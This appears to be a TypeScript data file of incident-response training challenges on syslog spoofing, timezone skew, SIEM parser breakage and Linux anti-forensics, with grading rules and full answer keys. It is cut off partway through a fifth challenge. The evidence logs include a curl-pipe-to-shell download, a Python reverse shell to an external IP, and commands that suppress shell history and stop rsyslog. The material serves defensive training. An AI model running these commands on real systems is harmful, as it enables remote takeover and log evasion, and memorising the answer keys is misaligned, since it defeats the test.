import type { AcademyServerChallengeDefinition } from '../types';

export const SYSLOG_SIEM_IR_CHALLENGES: readonly AcademyServerChallengeDefinition[] = [
  {
    challengeId: 'ir-01',
    contentVersion: '2.0',
    incidentId: 'INC-ACA-IR-01',
    topicSlug: 'syslog-siem-ir',
    orderInTopic: 1,
    title: 'Unauthenticated Legacy Syslog Injection Spoofing Firewall Telemetry',
    difficulty: 'Easy',
    severity: 'High',
    environment: 'Enterprise Rsyslog Collector & SIEM Pipeline',
    estimatedMinutes: 10,
    tags: ['syslog', 'log-spoofing', 'rsyslog', 'tls-6514'],
    learningObjectives: [
      'Spot forged unauthenticated plaintext syslog packets by comparing network transport metadata against claimed log source',
      'Identify insecure rsyslog `imudp` listeners accepting arbitrary subnet traffic',
      'Migrate syslog forwarding to mutually authenticated TLS over TCP/6514 (`imtcp` + `gtls`)',
    ],
    briefing:
      'SOC analysts noticed suspicious firewall "PERMIT" syslog messages claiming `fw-edge-01` (`10.80.0.1`) allowed traffic, yet `fw-edge-01` local logs have no matching entries. Packet captures at `siem-ingest-01` (`10.80.1.50`) reveal plaintext syslog spoofing.',
    objective:
      'Inspect the rsyslog configuration and packet metadata to locate the spoofing workstation and secure the syslog transport.',
    evidence: [
      { id: 'ev-1', label: 'siem-ingest-01 /etc/rsyslog.conf',
        category: 'Device Configuration',
        formatHint: 'config',
        sourceDevice: 'siem-ingest-01',
        content: [
          'module(load="imudp")',
          'input(type="imudp" port="514")',
          '# TLS imtcp on port 6514 NOT configured; no firewall source restriction on UDP/514',
        ].join('\n'),
      },
      {
        id: 'ev-2',
        label: 'tcpdump UDP/514 Capture on siem-ingest-01',
        category: 'Packet Capture',
        formatHint: 'text',
        sourceDevice: 'siem-ingest-01',
        content: [
          '11:02:14.221 IP 10.80.0.1.514 > 10.80.1.50.514: SYSLOG <134>Dec 10 11:02:14 fw-edge-01 %ASA-6-302013: Built outbound TCP connection',
          '11:02:18.904 IP 10.80.44.9.55120 > 10.80.1.50.514: SYSLOG <134>Dec 10 11:02:18 fw-edge-01 %ASA-6-302013: Built fake management permit for 10.80.44.9',
        ].join('\n'),
      },
    ],
    topology: null,
    hints: [
      'Compare the IP-layer source address of the second packet in ev-2 (`sport 55120`) against the claimed hostname inside the syslog payload body (`fw-edge-01`).',
      'Because `imudp` on `udp/514` lacks cryptographic identity or source-IP filtering, any workstation can inject arbitrary log lines into the SIEM.',
      'Disable `imudp` (`udp/514`), migrate to RFC 5425 Syslog-over-TLS (`tcp/6514`) with client certificate mTLS verification, and restrict SIEM ingest ACLs strictly to approved forwarders.',
    ],
    investigationFields: [
      {
        id: 'spoofing_host_ip',
        label: 'True Source IP Injecting Forged Firewall Syslog Entries',
        prompt: 'Enter the workstation IPv4 address logged in tcpdump sending fake `fw-edge-01` logs.',
        type: 'ip_cidr',
        weight: 35,
        required: true,
        placeholder: 'e.g., 198.18.240.10',
      },
      {
        id: 'insecure_transport',
        label: 'Unauthenticated Syslog Protocol/Port Allowing Spoofing',
        prompt: 'Enter the transport protocol and port currently configured in `/etc/rsyslog.conf`.',
        type: 'port_protocol',
        weight: 30,
        required: true,
        placeholder: 'e.g., tcp/8443',
      },
      {
        id: 'syslog_hardening',
        label: 'Required Syslog Integrity & Transport Controls',
        prompt: 'Select all required fixes.',
        type: 'multi_select',
        weight: 35,
        required: true,
        options: [
          { id: 'enable_tls_6514', label: 'Migrate plaintext syslog ingestion to Syslog-over-TLS (`tcp/6514`, RFC 5425) with mutual client certificate authentication' },
          { id: 'restrict_ingest_acl', label: 'Disable `imudp` on user-reachable networks and restrict SIEM ingest to authorized forwarder IPs' },
          { id: 'enable_udp_broadcast', label: 'Switch rsyslog to UDP broadcast `255.255.255.255:514`' },
          { id: 'trust_payload_hostname', label: 'Keep legacy syslog open to all workstations and filter only by the syslog payload header string' },
        ],
      },
    ],
    gradingRules: [
      {
        fieldId: 'spoofing_host_ip',
        canonicalAnswer: '10.80.44.9',
        acceptedAlternatives: ['10.80.44.9/32'],
        missedGuidance: 'Review ev-2 carefully to extract the exact IP address or CIDR prefix involved.',
      },
      {
        fieldId: 'insecure_transport',
        canonicalAnswer: 'udp/514',
        acceptedAlternatives: ['514/udp', 'syslog'],
        missedGuidance: 'Check `imudp port="514"` in ev-1.',
      },
      {
        fieldId: 'syslog_hardening',
        canonicalAnswer: ['enable_tls_6514', 'restrict_ingest_acl'],
        missedGuidance: 'Use Syslog-over-TLS (`tcp/6514`) with mTLS authentication and block unauthorized UDP/514 sources.',
      },
    ],
    solution: {
      canonicalAnswersByField: {
        spoofing_host_ip: '10.80.44.9',
        insecure_transport: 'udp/514',
        syslog_hardening: ['enable_tls_6514', 'restrict_ingest_acl'],
      },
      incidentSummary:
        'Workstation `10.80.44.9` exploited unauthenticated `imudp` (`udp/514`) on `siem-ingest-01` to inject forged `%ASA-6-302013` syslog records impersonating `fw-edge-01`.',
      rootCause:
        'Plaintext UDP/514 syslog has no sender authentication or transport encryption and was left reachable from user subnets.',
      supportingEvidence: [
        { artifactId: 'ev-1', artifactLabel: 'EV-1', finding: 'input(type="imudp" port="514")', supportsConclusion: 'Accepts unauthenticated UDP syslog datagrams.' },
        { artifactId: 'ev-2', artifactLabel: 'EV-2', finding: 'IP 10.80.44.9.55120 > 10.80.1.50.514 ... fw-edge-01', supportsConclusion: 'Proves payload hostname spoofing from 10.80.44.9.' },
      ],
      stepByStepWalkthrough: [
        'Compare network source IP (`10.80.44.9`) in ev-2 against the syslog message header (`fw-edge-01`).',
        'Verify `/etc/rsyslog.conf` runs `imudp` without TLS or ingress ACLs.',
      ],
      containmentSteps: [
        'Block `10.80.44.9` from SIEM ingest and quarantine the host for investigation.',
      ],
      remediationSteps: [
        'Configure RFC 5425 Syslog-over-TLS (`tcp/6514`) with client cert auth (`x509/name`), disable `imudp`, and lock down SIEM ingest via management VLAN ACLs.',
      ],
      verificationSteps: [
        'Confirm `ss -ulnp` no longer binds UDP/514 and test that unauthorized TCP/6514 connections fail TLS mTLS handshake.',
      ],
      keyTakeaways: [
        'Legacy UDP/514 syslog offers zero authenticity and allows trivial log injection/poisoning.',
        'Always authenticate log forwarders via TLS (TCP/6514) and isolate SIEM ingest interfaces.',
      ],
      mitreTechniques: ['T1070 - Indicator Removal', 'T1565 - Data Manipulation'],
      references: [
        { title: 'RFC 5425 - Transport Layer Security (TLS) Transport Mapping for Syslog', identifier: 'RFC 5425' },
      ],
    },
    verifiedAlternativeSubmissions: [
      {
        spoofing_host_ip: '10.80.44.9',
        insecure_transport: '514/udp',
        syslog_hardening: ['enable_tls_6514', 'restrict_ingest_acl'],
      },
    ],
  },
  {
    challengeId: 'ir-02',
    contentVersion: '2.0',
    incidentId: 'INC-ACA-IR-02',
    topicSlug: 'syslog-siem-ir',
    orderInTopic: 2,
    title: 'Multi-Timezone Log Skew Masking True Sequence of Initial Compromise',
    difficulty: 'Easy',
    severity: 'Medium',
    environment: 'Distributed Web, Auth & Switch Logs',
    estimatedMinutes: 10,
    tags: ['timeline-analysis', 'utc', 'timezone-skew', 'ir'],
    learningObjectives: [
      'Normalize multi-timezone timestamps (`-0500`, `+0100`, `UTC`) accurately to UTC before building an IR timeline',
      'Avoid false cause-and-effect assumptions caused by unaligned local system clocks',
      'Enforce UTC + NTP across all enterprise logging sources',
    ],
    briefing:
      'Junior analysts concluded that a local cron script ran *before* any external HTTP request because the Apache log reads `09:15:10` while `auth.log` reads `14:14:55`. Normalize every artifact to UTC to reconstruct the real sequence.',
    objective:
      'Convert all event timestamps to UTC, determine which event actually happened first, and identify the external initial-access IP.',
    evidence: [
      {
        id: 'ev-1',
        label: 'Web Proxy Access Log (Timezone: America/New_York EST -0500)',
        category: 'Web Logs',
        formatHint: 'text',
        sourceDevice: 'web-01',
        content: [
          '198.51.100.75 - - [10/Dec/2026:09:14:30 -0500] "POST /cgi-bin/upload.cgi HTTP/1.1" 200 1842',
          '198.51.100.75 - - [10/Dec/2026:09:15:10 -0500] "GET /health HTTP/1.1" 200 128',
        ].join('\n'),
      },
      {
        id: 'ev-2',
        label: 'Linux Host auth.log & auditd (Timezone: UTC +0000)',
        category: 'Host Logs',
        formatHint: 'text',
        sourceDevice: 'web-01',
        content: [
          '2026-12-10T14:14:42Z web-01 auditd: EXECVE uid=33(www-data) cmd="/bin/sh -c curl http://198.51.100.75/s.sh | sh"',
          '2026-12-10T14:14:55Z web-01 sshd[812]: Accepted publickey for deploy from 10.20.1.40',
        ].join('\n'),
      },
    ],
    topology: null,
    hints: [
      'A `-0500` offset is 5 hours behind UTC, so add 5 hours to the Apache access log timestamps in ev-1 before comparing them against the `+0000` UTC timestamps in ev-2.',
      'Compare normalized UTC timestamps: (1) `14:14:30Z` POST `/cgi-bin/upload.cgi` from `198.51.100.75`; (2) `14:14:42Z` `www-data` spawned `/bin/sh` (`auditd`); (3) `14:14:55Z` normal admin SSH.',
      'Standardize all host and network clocks on NTP + UTC (`timedatectl set-timezone UTC`) and store ISO-8601 offsets in SIEM ingestion.',
    ],
    investigationFields: [
      {
        id: 'utc_initial_access',
        label: 'Normalized UTC Timestamp of Initial POST /cgi-bin/upload.cgi',
        prompt: 'Convert `10/Dec/2026:09:14:30 -0500` to UTC (`HH:MM:SSZ` or full ISO UTC).',
        type: 'short_text',
        weight: 35,
        required: true,
        placeholder: 'e.g., 08:30:00Z',
      },
      {
        id: 'initial_src_ip',
        label: 'External IP Responsible for Initial Exploitation',
        prompt: 'Identify the external source IP responsible for the earliest confirmed initial access event.',
        type: 'ip_cidr',
        weight: 30,
        required: true,
        placeholder: 'e.g., 198.18.240.10',
      },
      {
        id: 'timeline_fixes',
        label: 'Chronological Conclusion & Logging Best Practices',
        prompt: 'Select all accurate statements.',
        type: 'multi_select',
        weight: 35,
        required: true,
        options: [
          { id: 'web_exploit_first', label: 'The HTTP upload preceded the `www-data` shell execution (`14:14:42Z`) by 12 seconds once normalized to UTC' },
          { id: 'standardize_utc_ntp', label: 'Configure all servers and network appliances to log in UTC (`+0000`) synchronized via authenticated NTP' },
          { id: 'ssh_caused_shell', label: 'The `deploy` SSH login at `14:14:55Z` occurred before the HTTP upload' },
          { id: 'strip_offsets', label: 'Remove timezone offsets from Apache logs to simplify parsing' },
        ],
      },
    ],
    gradingRules: [
      {
        fieldId: 'utc_initial_access',
        canonicalAnswer: '14:14:30Z',
        acceptedAlternatives: ['2026-12-10T14:14:30Z', '14:14:30 UTC', '14:14:30'],
        missedGuidance: 'Re-examine the evidence artifacts to identify the exact technical indicator, setting, or value documented in the telemetry.',
      },
      {
        fieldId: 'initial_src_ip',
        canonicalAnswer: '198.51.100.75',
        acceptedAlternatives: ['198.51.100.75/32'],
        missedGuidance: 'Check the client IP on the `09:14:30 -0500` POST line in ev-1.',
      },
      {
        fieldId: 'timeline_fixes',
        canonicalAnswer: ['web_exploit_first', 'standardize_utc_ntp'],
        missedGuidance: 'In UTC, `14:14:30Z` (POST) happened before `14:14:42Z` (shell), and all logging infra should standardize on UTC + NTP.',
      },
    ],
    solution: {
      canonicalAnswersByField: {
        utc_initial_access: '14:14:30Z',
        initial_src_ip: '198.51.100.75',
        timeline_fixes: ['web_exploit_first', 'standardize_utc_ntp'],
      },
      incidentSummary:
        'Unaligned timezones (`-0500` EST on Apache vs `UTC` on `auditd`) misled triage. Normalizing `09:14:30 -0500` to `14:14:30Z` proves `198.51.100.75` exploited `/cgi-bin/upload.cgi` 12 seconds before `www-data` executed the reverse shell at `14:14:42Z`.',
      rootCause:
        'Web server logged local `-0500` timestamps while host security logs used UTC, distorting naive chronological sorting.',
      supportingEvidence: [
        { artifactId: 'ev-1', artifactLabel: 'EV-1', finding: '198.51.100.75 ... [10/Dec/2026:09:14:30 -0500] POST /cgi-bin/upload.cgi', supportsConclusion: 'Converts to 14:14:30Z (earliest event).' },
        { artifactId: 'ev-2', artifactLabel: 'EV-2', finding: '2026-12-10T14:14:42Z auditd: EXECVE uid=33(www-data)', supportsConclusion: 'Occurs 12 seconds after POST upload.' },
      ],
      stepByStepWalkthrough: [
        'Add +05:00 to `09:14:30 -0500` yielding `14:14:30Z`.',
        'Order events in UTC: `14:14:30Z` upload -> `14:14:42Z` `www-data` shell -> `14:14:55Z` admin login.',
      ],
      containmentSteps: [
        'Block `198.51.100.75`, isolate `web-01`, and remove `/cgi-bin/upload.cgi` / dropped `s.sh` artifacts.',
      ],
      remediationSteps: [
        'Standardize all enterprise logging systems to UTC synchronized via NTP and preserve explicit ISO-8601 timezone offsets in SIEM parsers.',
      ],
      verificationSteps: [
        'Confirm `timedatectl` shows `Time zone: Etc/UTC` across servers and SIEM normalizes offsets on ingest.',
      ],
      keyTakeaways: [
        'Never build an incident timeline from raw log timestamps without verifying timezone offsets and NTP drift.',
      ],
      mitreTechniques: ['T1190 - Exploit Public-Facing Application', 'T1059.004 - Unix Shell'],
      references: [
        { title: 'NIST SP 800-92 - Guide to Computer Security Log Management', identifier: 'NIST SP 800-92' },
      ],
    },
    verifiedAlternativeSubmissions: [
      {
        utc_initial_access: '2026-12-10T14:14:30Z',
        initial_src_ip: '198.51.100.75',
        timeline_fixes: ['web_exploit_first', 'standardize_utc_ntp'],
      },
    ],
  },
  {
    challengeId: 'ir-03',
    contentVersion: '2.0',
    incidentId: 'INC-ACA-IR-03',
    topicSlug: 'syslog-siem-ir',
    orderInTopic: 3,
    title: 'Broken SIEM Parser Schema Causing Silent Detection Blindness After Firmware Upgrade',
    difficulty: 'Easy',
    severity: 'High',
    environment: 'SIEM Ingest Pipeline & Edge VPN Concentrator',
    estimatedMinutes: 10,
    tags: ['siem-parser', 'detection-engineering', 'blind-spot', 'vpn'],
    learningObjectives: [
      'Diagnose SIEM detection outages caused by vendor log schema changes after upgrades',
      'Correlate raw syslog payloads against parser extraction regexes and dead-letter queues',
      'Monitor parser drop/unparsed metrics as critical SIEM health alerts',
    ],
    briefing:
      'Detection rule `VPN-BruteForce-High` has fired ZERO alerts for 48 hours right after `vpn-gw-01` upgraded firmware. Yet users report lockouts and raw `rsyslog` archives show thousands of failed logins from an external/untrusted host.',
    objective:
      'Compare the new raw syslog line against the SIEM parser definition and ingest metrics to identify why alerts broke.',
    evidence: [
      {
        id: 'ev-1',
        label: 'vpn-gw-01 Raw Syslog vs SIEM Parser Pattern',
        category: 'SIEM Config',
        formatHint: 'text',
        sourceDevice: 'siem-parser-01',
        content: [
          '# Raw syslog emitted AFTER firmware upgrade:',
          '2026-12-10T06:11:04Z vpn-gw-01 AUTH_FAIL user="jdoe" source-ip=203.0.113.82 reason="bad_password"',
          '',
          '# SIEM Parser Regex (vpn_auth_v1):',
          'pattern = AUTH_FAIL user="(?P<user>[^"]+)" src_ip=(?P<src_ip>\\S+) reason="(?P<reason>[^"]+)"',
          '# Rule VPN-BruteForce-High triggers on: event.category == "vpn_auth_fail" AND count(src_ip) >= 20 in 5m',
        ].join('\n'),
      },
      {
        id: 'ev-2',
        label: 'SIEM Ingest Queue Metrics',
        category: 'SIEM Telemetry',
        formatHint: 'json',
        sourceDevice: 'siem-parser-01',
        content: JSON.stringify(
          {
            pipeline: 'vpn_auth_v1',
            events_received_1h: 4920,
            parsed_ok_1h: 0,
            unparsed_dlq_1h: 4920,
            last_successful_match: '2026-12-08T09:00:00Z (exact time of vpn-gw-01 upgrade)',
          },
          null,
          2
        ),
      },
    ],
    topology: null,
    hints: [
      'Compare the exact key-value field names emitted in the post-upgrade raw syslog line in ev-1 against the regex capture group expected by `vpn_auth_v1`.',
      'Because `source-ip=` didn’t match `src_ip=`, 100% of `4920` events failed parsing (`unparsed_dlq_1h: 4920`), starving `VPN-BruteForce-High`.',
      'Update the parser to accept `(?:src_ip|source-ip)=`, reprocess the dead-letter backlog, and add SIEM alerting on `unparsed_dlq` spikes or sudden parsed-event drops.',
    ],
    investigationFields: [
      {
        id: 'changed_field_token',
        label: 'New Key Name Emitted by vpn-gw-01 That Broke the Parser',
        prompt: 'Which key name in the new raw log replaced `src_ip=`?',
        type: 'short_text',
        weight: 35,
        required: true,
        placeholder: 'Enter exact identifier or technical value from the artifacts',
      },
      {
        id: 'attacking_ip',
        label: 'Brute-Force Source IP Buried in Unparsed Queue',
        prompt: 'Enter the external IPv4 address logged in the raw `AUTH_FAIL` event.',
        type: 'ip_cidr',
        weight: 30,
        required: true,
        placeholder: 'e.g., 198.18.240.10',
      },
      {
        id: 'detection_eng_fixes',
        label: 'Detection Engineering Fixes Required',
        prompt: 'Select all required actions.',
        type: 'multi_select',
        weight: 35,
        required: true,
        options: [
          { id: 'update_regex_and_replay', label: 'Update `vpn_auth_v1` parser to match both the legacy and post-upgrade IP field names and replay the 48h unparsed backlog' },
          { id: 'alert_on_dlq', label: 'Monitor parser drop/DLQ rates and include SIEM pipeline validation in appliance upgrade change checklists' },
          { id: 'lower_threshold_1', label: 'Lower `VPN-BruteForce-High` threshold to 1 without fixing `vpn_auth_v1`' },
          { id: 'drop_unparsed_silently', label: 'Discard `unparsed_dlq` logs automatically so storage stays low' },
        ],
      },
    ],
    gradingRules: [
      {
        fieldId: 'changed_field_token',
        canonicalAnswer: 'source-ip',
        acceptedAlternatives: ['source-ip='],
        missedGuidance: 'Review ev-1 to identify the exact technical indicator, setting, or value documented in the telemetry.',
      },
      {
        fieldId: 'attacking_ip',
        canonicalAnswer: '203.0.113.82',
        acceptedAlternatives: ['203.0.113.82/32'],
        missedGuidance: 'Check the IP on the `AUTH_FAIL` line in ev-1.',
      },
      {
        fieldId: 'detection_eng_fixes',
        canonicalAnswer: ['update_regex_and_replay', 'alert_on_dlq'],
        missedGuidance: 'Fix the parser regex + replay the unparsed logs, and add DLQ monitoring + post-upgrade SIEM checks.',
      },
    ],
    solution: {
      canonicalAnswersByField: {
        changed_field_token: 'source-ip',
        attacking_ip: '203.0.113.82',
        detection_eng_fixes: ['update_regex_and_replay', 'alert_on_dlq'],
      },
      incidentSummary:
        'A firmware upgrade on `vpn-gw-01` changed `src_ip=` to `source-ip=`, causing `vpn_auth_v1` to route all 4,920/hr `AUTH_FAIL` events to `unparsed_dlq` and blinding `VPN-BruteForce-High` to attacks from `203.0.113.82`.',
      rootCause:
        'Brittle parser regex (`src_ip=`) combined with lack of parser failure alerting and post-upgrade SIEM verification.',
      supportingEvidence: [
        { artifactId: 'ev-1', artifactLabel: 'EV-1', finding: 'source-ip=203.0.113.82 vs parser src_ip=', supportsConclusion: 'Exact field name mismatch.' },
        { artifactId: 'ev-2', artifactLabel: 'EV-2', finding: 'parsed_ok_1h: 0, unparsed_dlq_1h: 4920', supportsConclusion: 'Proves 100% parse failure since upgrade.' },
      ],
      stepByStepWalkthrough: [
        'Notice `parsed_ok_1h: 0` starting at the exact upgrade timestamp in ev-2.',
        'Diff the raw log (`source-ip=`) against `vpn_auth_v1` (`src_ip=`).',
      ],
      containmentSteps: [
        'Block `203.0.113.82` and patch `vpn_auth_v1` immediately, then re-ingest the 48-hour DLQ to detect any compromised accounts.',
      ],
      remediationSteps: [
        'Alert whenever `unparsed_dlq` spikes or `parsed_ok` drops to zero, and require SIEM telemetry verification before closing device upgrade tickets.',
      ],
      verificationSteps: [
        'Confirm `parsed_ok_1h` matches `events_received_1h` and `VPN-BruteForce-High` fires cleanly in test simulation.',
      ],
      keyTakeaways: [
        'Silent SIEM parser breakage turns high-confidence detections into total blind spots.',
        'Monitor SIEM pipeline health (`parsed_ok` vs `unparsed_dlq`) as Tier-1 operational telemetry.',
      ],
      mitreTechniques: ['T1110.003 - Password Spraying', 'T1562.002 - Impair Defenses: Disable Windows Event Logging'],
      references: [
        { title: 'MITRE ATT&CK Detection Engineering & Pipeline Health', identifier: 'MITRE D3FEND' },
      ],
    },
    verifiedAlternativeSubmissions: [
      {
        changed_field_token: 'source-ip=',
        attacking_ip: '203.0.113.82',
        detection_eng_fixes: ['update_regex_and_replay', 'alert_on_dlq'],
      },
    ],
  },
  {
    challengeId: 'ir-04',
    incidentId: 'INC-ACA-IR-04',
    topicSlug: 'syslog-siem-ir',
    orderInTopic: 4,
    title: 'Detecting Evasive Linux Shell Activity Despite HISTFILE Suppression & Tampered Rsyslog',
    difficulty: 'Medium',
    severity: 'Critical',
    environment: 'Linux ERP Server with Kernel Auditd & EDR',
    estimatedMinutes: 15,
    tags: ['auditd', 'anti-forensics', 'defense-evasion', 'execve'],
    learningObjectives: [
      'Detect anti-forensics techniques (`unset HISTFILE`, `rsyslog` service tampering) on Linux hosts',
      'Pivot to kernel-level `auditd` `SYSCALL`/`EXECVE` records when shell history and user-space syslog are suppressed',
      'Reconstruct decoded payload execution and C2 destination from audit logs',
    ],
    briefing:
      'IR responders checking `app-erp-02` (`10.30.18.14`) found `/root/.bash_history` truncated to 0 bytes and `rsyslog` stopped since 04:10Z. Fortunately, kernel `auditd` immutable rules remained running and captured process telemetry.',
    objective:
      'Correlate `auditd` logs, `systemctl` telemetry, and network connections to reconstruct what commands ran and how persistence/evasion was attempted.',
    evidence: [
      {
        id: 'ev-1',
        label: 'app-erp-02 Bash History & Rsyslog Status',
        category: 'Host Telemetry',
        formatHint: 'text',
        sourceDevice: 'app-erp-02',
        content: [
          '$ ls -la /root/.bash_history',
          '-rw------- 1 root root 0 Dec 10 04:10 /root/.bash_history',
          '$ systemctl status rsyslog',
          'Active: inactive (dead) since Thu 2026-12-10 04:10:08Z (stopped by pid 4102)',
        ].join('\n'),
      },
      {
        id: 'ev-2',
        label: '/var/log/audit/audit.log (Captured by immutable -e 2 kernel rules)',
        category: 'Audit Logs',
        formatHint: 'text',
        sourceDevice: 'app-erp-02',
        content: [
          'type=EXECVE msg=audit(1796875806.101:412): argc=3 a0="export" a1="HISTFILE=/dev/null" a2="HISTSIZE=0"',
          'type=EXECVE msg=audit(1796875808.220:413): argc=3 a0="systemctl" a1="stop" a2="rsyslog"',
          'type=EXECVE msg=audit(1796875815.504:418): argc=3 a0="python3" a1="-c" a2="import socket,os,pty;s=socket.socket();s.connect((\'198.51.100.145\',4443));os.dup2(s.fileno(),0);pty.spawn(\'/bin/bash\')"',
          'type=SYSCALL msg=audit(1796875815.504:418): arch=c000003e syscall=59 success=yes uid=0 euid=0 tty=pts0 comm="python3" exe="/usr/bin/python3.11"',
        ].join('\n'),
      },
      {
        id: 'ev-3',
        label: 'Perimeter Firewall Outbound Connection Log',
        category: 'Firewall Logs',
        formatHint: 'json',
        sourceDevice: 'fw-core-01',
        content: JSON.stringify(
          {
            ts: '2026-12-10T04:10:15Z',
            src_ip: '10.30.18.14',
            dst_ip: '198.51.100.145',
            dst_port: 4443,
            proto: 'TCP',
            action: 'ALLOWED',
          },
          null,
          2
        ),
      },
    ],
    topology: {
      summary: 'Linux ERP server forwards local logs to SIEM collector while maintaining outbound network connectivity through perimeter firewall.',
      nodes: [
        { id: 'erp', label: 'app-erp-02', type: 'server', role: 'server', zone: 'internal', ipOrCidr: '10.30.18.14' },
        { id: 'fw', label: 'fw-core-01', type: 'firewall', role: 'firewall', zone: 'edge', ipOrCidr: '10.30.0.1' },
        { id: 'c2', label: 'External Endpoint', type: 'endpoint', role: 'external', zone: 'external', ipOrCidr: '198.51.100.145' },
      ],
      links: [
        { from: 'erp', to: 'fw', label: 'python3 reverse shell' },
        { from: 'fw', to: 'c2', label: 'TCP/4443' },
      ],
    },
    hints: [
      '`.bash_history` is purely user-space and trivial to defeat (`HISTFILE=/dev/null`), whereas `auditd` with `-e 2` captures `EXECVE` syscalls directly inside the Linux kernel.',
      'Look at `audit.log` (ev-2): PID stopped `rsyslog` at `04:10:08Z`, then launched a `python3` reverse shell connecting to `198.51.100.145` on `tcp/4443` under `uid=0` (`root`).',
      'Alert in SIEM immediately on `systemctl stop rsyslog` or `auditd` heartbeat loss, stream `auditd` off-box via immutable kernel rules (`-e 2`), and restrict outbound server egress.',
    ],
    investigationFields: [
      {
        id: 'c2_ip',
        label: 'External C2 IP Contacted by the Python Reverse Shell',
        prompt: 'Enter the external IPv4 address from `audit.log` and `fw-core-01`.',
        type: 'ip_cidr',
        weight: 25,
        required: true,
        placeholder: 'e.g., 198.18.240.10',
      },
      {
        id: 'c2_port',
        label: 'Protocol and Port of the Outbound Reverse Shell',
        prompt: 'Provide the protocol and port used by `python3`.',
        type: 'port_protocol',
        weight: 25,
        required: true,
        placeholder: 'e.g., tcp/8443',
      },
      {
        id: 'evasion_commands',
        label: 'Anti-Forensics Actions Observed in Auditd',
        prompt: 'Select all anti-forensics actions recorded before the reverse shell launched.',
        type: 'multi_select',
        weight: 25,
        required: true,
        options: [
          { id: 'histfile_null', label: 'Set `HISTFILE=/dev/null` and `HISTSIZE=0` to suppress bash command history' },
          { id: 'stopped_rsyslog', label: 'Executed `systemctl stop rsyslog` to halt user-space syslog forwarding' },
          { id: 'uninstalled_python', label: 'Removed `/usr/bin/python3.11` from disk' },
          { id: 'enabled_selinux', label: 'Switched SELinux to Enforcing mode' },
        ],
      },
      {
        id: 'ir_hardening',
        label: 'IR & Telemetry Hardening Controls',
        prompt: 'Select all controls needed to prevent blind spots from log tampering.',
        type: 'multi_select',
        weight: 25,
        required: true,
        options: [
          { id: 'heartbeat_and_service_stop_alert', label: 'Alert on log-forwarder stop commands (`systemctl stop rsyslog`) and SIEM host heartbeat silence' },
          { id: 'immutable_auditd_offbox', label: 'Keep `auditd` immutable (`-e 2`) with dedicated off-host telemetry forwarding and block arbitrary server egress' },
          { id: 'rely_on_bash_history', label: 'Use `.bash_history` as the primary forensic audit trail' },
        ],
      },
    ],
    gradingRules: [
      {
        fieldId: 'c2_ip',
        canonicalAnswer: '198.51.100.145',
        acceptedAlternatives: ['198.51.100.145/32'],
        missedGuidance: 'Check the `s.connect(...)` target in ev-2 and `dst_ip` in ev-3.',
      },
      {
        fieldId: 'c2_port',
        canonicalAnswer: 'tcp/4443',
        acceptedAlternatives: ['4443/tcp'],
        missedGuidance: 'Check `dst_port` in ev-3 (`4443`).',
      },
      {
        fieldId: 'evasion_commands',
        canonicalAnswer: ['histfile_null', 'stopped_rsyslog'],
        missedGuidance: 'Both `HISTFILE=/dev/null` (`HISTSIZE=0`) and `systemctl stop rsyslog` appear sequentially in `audit.log` (ev-2).',
      },
      {
        fieldId: 'ir_hardening',
        canonicalAnswer: ['heartbeat_and_service_stop_alert', 'immutable_auditd_offbox'],
        missedGuidance: 'Alert on logging-service termination/heartbeat loss and retain immutable kernel `auditd` (`-e 2`) + strict server egress controls.',
      },
    ],
    solution: {
      canonicalAnswersByField: {
        c2_ip: '198.51.100.145',
        c2_port: 'tcp/4443',
        evasion_commands: ['histfile_null', 'stopped_rsyslog'],
        ir_hardening: ['heartbeat_and_service_stop_alert', 'immutable_auditd_offbox'],
      },
      incidentSummary:
        'An attacker with root shell on `app-erp-02` suppressed bash history (`HISTFILE=/dev/null`, `HISTSIZE=0`) and stopped `rsyslog`, but immutable kernel `auditd` (`-e 2`) recorded both evasion commands plus a `python3` reverse shell to `198.51.100.145:4443`.',
      rootCause:
        'User-space logging (`bash_history`, unprotected `rsyslog`) can be silenced by root; only kernel-level immutable `auditd`/EDR and off-host forwarding preserve tamper-resistant evidence.',
      supportingEvidence: [
        { artifactId: 'ev-1', artifactLabel: 'EV-1', finding: '.bash_history size 0 / rsyslog inactive (dead)', supportsConclusion: 'Demonstrates user-space log suppression.' },
        { artifactId: 'ev-2', artifactLabel: 'EV-2', finding: 'EXECVE export HISTFILE=/dev/null / systemctl stop rsyslog / python3 ... 198.51.100.145, 4443', supportsConclusion: 'Preserves full command line at kernel level.' },
      ],
      stepByStepWalkthrough: [
        'Note missing `.bash_history` and dead `rsyslog` in ev-1.',
        'Pivot to kernel `audit.log` (ev-2) to reconstruct `HISTFILE=/dev/null`, `systemctl stop rsyslog`, and `python3` C2 connection to `198.51.100.145:4443`.',
      ],
      containmentSteps: [
        'Isolate `app-erp-02`, block `198.51.100.145:4443`, and capture memory/filesystem artifacts prior to clean rebuild.',
      ],
      remediationSteps: [
        'Monitor logging-daemon heartbeats & tamper commands, keep `auditd -e 2`, stream EDR/audit events off-box, and block unapproved server egress.',
      ],
      verificationSteps: [
        'Confirm immutable `auditctl -s` reports `enabled 2` and SIEM triggers high-severity alert on `systemctl stop rsyslog/auditd` tests.',
      ],
      keyTakeaways: [
        'Never rely on `.bash_history` for security auditing.',
        'Immutable kernel `auditd` (`-e 2`) + off-host streaming defeats user-space history clearing.',
      ],
      mitreTechniques: ['T1070.003 - Clear Command History', 'T1562.002 - Impair Defenses', 'T1059.006 - Python'],
      references: [
        { title: 'Linux Auditd Hardening & Immutable Rules (-e 2)', identifier: 'auditctl(8)' },
      ],
    },
    verifiedAlternativeSubmissions: [
      {
        c2_ip: '198.51.100.145',
        c2_port: '4443/tcp',
        evasion_commands: ['histfile_null', 'stopped_rsyslog'],
        ir_hardening: ['heartbeat_and_service_stop_alert', 'immutable_auditd_offbox'],
      },
    ],
  },
  {
    challengeId: 'ir-05',
    contentVersion: '2.0',
    incidentId: 'INC-ACA-IR-05',
    topicSlug: 'syslog-siem-ir',
    orderInTopic: 5,
    title: 'High-Volume Exfiltration Masked by UDP Syslog Kernel Receive Buffer Drops',
    difficulty: 'Medium',
    severity: 'High',
    environment: 'High-Throughput Firewall Logging & SIEM Collector',
    estimatedMinutes: 15,
    tags: ['syslog', 'packet-loss', 'netflow', 'siem-telemetry'],
    learningObjectives: [
      'Correlate Linux `netstat -su` / `RcvbufErrors` UDP receive buffer drops with missing SIEM firewall events',
      'Spot mismatches between NetFlow volumetric egress telemetry and sparse firewall syslog records',
      'Upgrade high-volume syslog pipelines to reliable TCP/TLS, disk-assisted queues, and tuned kernel buffers',
    ],
    briefing:
